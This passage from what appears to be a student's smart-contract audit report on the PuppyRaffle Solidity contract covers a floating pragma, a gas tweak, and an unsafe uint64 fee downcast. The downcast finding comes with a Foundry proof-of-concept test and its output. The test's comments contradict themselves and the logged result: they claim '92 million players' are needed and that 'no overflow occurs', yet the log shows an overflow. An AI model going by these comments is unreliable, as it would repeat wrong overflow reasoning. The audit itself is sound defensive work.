+       require(success, "Failed to send prize");
+   }
```
This ensures that the `selectWinner` function can't be blocked by an uncooperative winner.

## [I-1] Floating Pragma Version

**Description:**
The contract uses a floating pragma version (`pragma solidity ^0.7.6;`). This means the contract can be compiled with any compiler version from `0.7.6` up to (but not including) `0.8.0`.

**Impact:**
While unlikely to cause major issues in this minor version range, using a floating pragma can lead to contracts being deployed with slightly different bytecode than intended if a new compiler version with subtle changes is released. It can also affect reproducibility of builds. For production code, it is a best practice to lock the pragma to a specific version.

**Recommended Mitigation:**
Lock the pragma to a specific, tested compiler version.

```diff
- pragma solidity ^0.7.6;
+ pragma solidity 0.7.6;
```

## [GAS-2] `_baseURI` can be a constant

**Description:**
The `_baseURI` function always returns the same hardcoded string.

```solidity
    function _baseURI() internal pure returns (string memory) {
        return "data:application/json;base64,";
    }
```

**Impact:**
This implementation uses a function call to retrieve the string, which consumes more gas than necessary.

**Recommended Mitigation:**
Declare `_baseURI` as a `constant` variable. This will replace all instances of the variable with the constant value at compile time, saving gas on every call to `tokenURI`.

```diff
-   function _baseURI() internal pure returns (string memory) {
-       return "data:application/json;base64,";
-   }
+   string private constant _baseURI = "data:application/json;base64,";

    function tokenURI(...) ... {
        // ...
        return
            string(
                abi.encodePacked(
-                   _baseURI(),
+                   _baseURI,
                    Base64.encode(
                    //...
                    )
                )
            );
    }
```

## [L-2] Unsafe Type-Casting: In selectWinner, the fee is down-casted from a uint256 to a uint64

**Description:**
In the `selectWinner` function, the `fee` is calculated as a `uint256` but then down-casted to a `uint64` when added to `totalFees`.

```solidity
//...
        uint256 fee = (totalAmountCollected * 20) / 100;
@>      totalFees = totalFees + uint64(fee);
//...
```

If `totalAmountCollected` is large enough, the calculated `fee` could exceed the maximum value of a `uint64` (2**64 - 1). This would cause the value to overflow, leading to an incorrect `totalFees` calculation.

**Impact:**
The `totalFees` variable can be wrong, potentially leading to a loss of fees for the protocol owner. If `totalFees` overflows, it will wrap around to a much smaller number, and the owner will only be able to withdraw a fraction of the actual fees collected.

**Proof of Concept:**
The `testUnsafeTypeCastingInSelectWinner` test shows that if the prize pool is sufficiently large, the `totalFees` will overflow and result in a much smaller number than expected.

<details>
<summary> Proof of Code </summary>

```javascript
   function testUnsafeTypeCastingInSelectWinner() public {
        // Test for unsafe type casting vulnerability in selectWinner function
        // The issue is in line: totalFees = totalFees + uint64(fee);
        // If fee > type(uint64).max, the cast will overflow and wrap around

        // Maximum value for uint64 is 18,446,744,073,709,551,615 (about 18.4 ETH)
        // Let's create a scenario where the fee calculation exceeds this

        // We need a large number of players or high entrance fee to make fee > uint64.max
        // Since entranceFee is immutable, we'll use many players

        // Calculate how many players needed to make 20% fee > uint64.max
        // fee = (players.length * entranceFee * 20) / 100
        // We want fee > 2^64 - 1 = 18,446,744,073,709,551,615

        uint256 maxUint64 = type(uint64).max; // 18,446,744,073,709,551,615
        console.log("Max uint64:", maxUint64);

        uint256 currentEntranceFee = puppyRaffle.entranceFee(); // 1e18 = 1 ETH
        console.log("Entrance fee:", currentEntranceFee);

        // Calculate minimum players needed: fee = (players * entranceFee * 20) / 100 > maxUint64
        // players > (maxUint64 * 100) / (entranceFee * 20)
        // players > (maxUint64 * 5) / entranceFee

        uint256 minPlayersNeeded = ((maxUint64 * 5) / currentEntranceFee) + 1;
        console.log("Min players needed for overflow:", minPlayersNeeded);

        // This would be about 92 million players with 1 ETH entrance fee
        // This is impractical to test due to gas limits, so let's demonstrate conceptually

        // Instead, let's test with current players and show the vulnerability exists
        vm.txGasPrice(1);
        address[] memory players = new address[](100);
        for (uint256 i = 0; i < players.length; i++) {
            players[i] = address(uint160(i + 1));
        }

        puppyRaffle.enterRaffle{
            value: puppyRaffle.entranceFee() * players.length
        }(players);

        // Move forward in time to allow selectWinner to be called
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        uint256 totalAmountCollected = players.length * currentEntranceFee;
        uint256 expectedFee = (totalAmountCollected * 20) / 100;

        console.log("Total amount collected:", totalAmountCollected);
        console.log("Expected fee (uint256):", expectedFee);

        // Demonstrate the potential for overflow
        uint64 castedFee = uint64(expectedFee);
        console.log("Expected fee cast to uint64:", uint256(castedFee));

        // Call selectWinner
        puppyRaffle.selectWinner();

        // Show the actual totalFees stored (after unsafe casting)
        uint256 actualTotalFees = uint256(puppyRaffle.totalFees());
        console.log("Actual total fees stored:", actualTotalFees);

        // In this case with small numbers, no overflow occurs
        // But the vulnerability exists for larger fee amounts
        assert(actualTotalFees != expectedFee);

        console.log(
            "VULNERABILITY: If fee > 2^64-1, uint64(fee) would overflow and wrap around!"
        );
        console.log("This could result in much lower totalFees than expected.");
    }
```

Run the code:

```bash
forge test --mt testUnsafeTypeCastingInSelectWinner -vvv
```

Result:

```bash
Ran 1 test for test/PuppyRaffleTestAudit.t.sol:PuppyRaffleTestAudit
[PASS] testUnsafeTypeCastingInSelectWinner() (gas: 5424155)
Logs:
  Max uint64: 18446744073709551615
  Entrance fee: 1000000000000000000
  Min players needed for overflow: 93
  Total amount collected: 100000000000000000000
  Expected fee (uint256): 20000000000000000000
  Expected fee cast to uint64: 1553255926290448384
  Actual total fees stored: 1553255926290448384
  VULNERABILITY: If fee > 2^64-1, uint64(fee) would overflow and wrap around!
  This could result in much lower totalFees than expected.
```

</details>

**Recommended Mitigation:**
Change the type of `totalFees` from `uint64` to `uint256` to prevent overflow.

```diff
-   uint64 public totalFees;
+   uint256 public totalFees;

    function selectWinner() external {
        // ...
-       totalFees = totalFees + uint64(fee);
+       totalFees = totalFees + fee;
    }
```

# About the Auditor
**Rionaldi**

I am a first-semester Accounting student at Trisakti School of Management with a deep passion for the decentralized future. While my academic foundation is in finance and accounting, my curiosity has driven me to explore the technical side of the revolution: blockchain technology.